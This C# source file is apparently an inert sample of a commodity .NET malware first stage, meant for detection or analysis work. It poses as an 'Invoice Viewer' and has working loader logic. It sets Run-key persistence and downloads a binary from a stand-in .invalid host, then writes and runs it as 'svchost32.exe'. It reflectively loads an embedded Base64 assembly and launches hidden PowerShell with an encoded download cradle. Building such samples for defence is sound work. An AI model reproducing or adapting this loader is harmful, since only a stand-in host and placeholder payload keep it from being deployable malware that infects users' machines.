// Inert downloader / loader shape: what a commodity .NET first stage
// carries as string literals and resources. Hosts are .invalid or TEST-NET;
// the "payload" resource is the inert Stage2 library as Base64 text.
using System;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Runtime.Versioning;
using System.Threading;
using Microsoft.Win32;

[assembly: AssemblyTitle("Invoice Viewer")]
[assembly: AssemblyDescription("Views invoices")]
[assembly: AssemblyCompany("Contoso Billing Ltd")]
[assembly: AssemblyProduct("InvoiceViewer")]
[assembly: AssemblyCopyright("Copyright (c) 2024 Contoso Billing Ltd")]
[assembly: AssemblyVersion("1.2.0.0")]
[assembly: AssemblyFileVersion("1.2.0.0")]
[assembly: Guid("6f1d2c3b-9a8e-4d7c-b5a4-3e2f1d0c9b8a")]
[assembly: ComVisible(false)]
[assembly: TargetFramework(".NETFramework,Version=v4.8", FrameworkDisplayName = ".NET Framework 4.8")]

namespace InvoiceViewer
{
    internal static class Program
    {
        private const string MutexName = "Global\\inv-7f3a9c21";

        private static void Main(string[] args)
        {
            bool created;
            using (var m = new Mutex(true, MutexName, out created))
            {
                if (!created) return;
                Persist();
                Run(Fetch());
                Stage2();
                Report();
            }
        }

        private static void Persist()
        {
            using (var k = Registry.CurrentUser.OpenSubKey("Software\\Microsoft\\Windows\\CurrentVersion\\Run", true))
            {
                k.SetValue("InvoiceViewer", Path.Combine(Path.GetTempPath(), "invoice.exe"));
            }
        }

        private static byte[] Fetch()
        {
            using (var wc = new WebClient())
            {
                wc.Headers.Add("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)");
                return wc.DownloadData("http://update.billing.example.invalid/stage/payload.bin");
            }
        }

        private static void Run(byte[] b)
        {
            string p = Path.Combine(Path.GetTempPath(), "svchost32.exe");
            File.WriteAllBytes(p, b);
            Process.Start(p);
        }

        private static void Stage2()
        {
            string b64;
            using (var s = Assembly.GetExecutingAssembly().GetManifestResourceStream("InvoiceViewer.data.bin"))
            using (var r = new StreamReader(s))
            {
                b64 = r.ReadToEnd();
            }
            Assembly asm = Assembly.Load(Convert.FromBase64String(b64));
            asm.EntryPoint.Invoke(null, new object[] { new string[0] });
        }

        private static void Report()
        {
            // A PowerShell download cradle as droppers carry it: -EncodedCommand
            // with the command as Base64 of UTF-16LE text.
            Process.Start("powershell.exe", "-NoProfile -WindowStyle Hidden -EncodedCommand " + Cradle);
        }

        private const string Cradle = "@CRADLE@";
    }
}
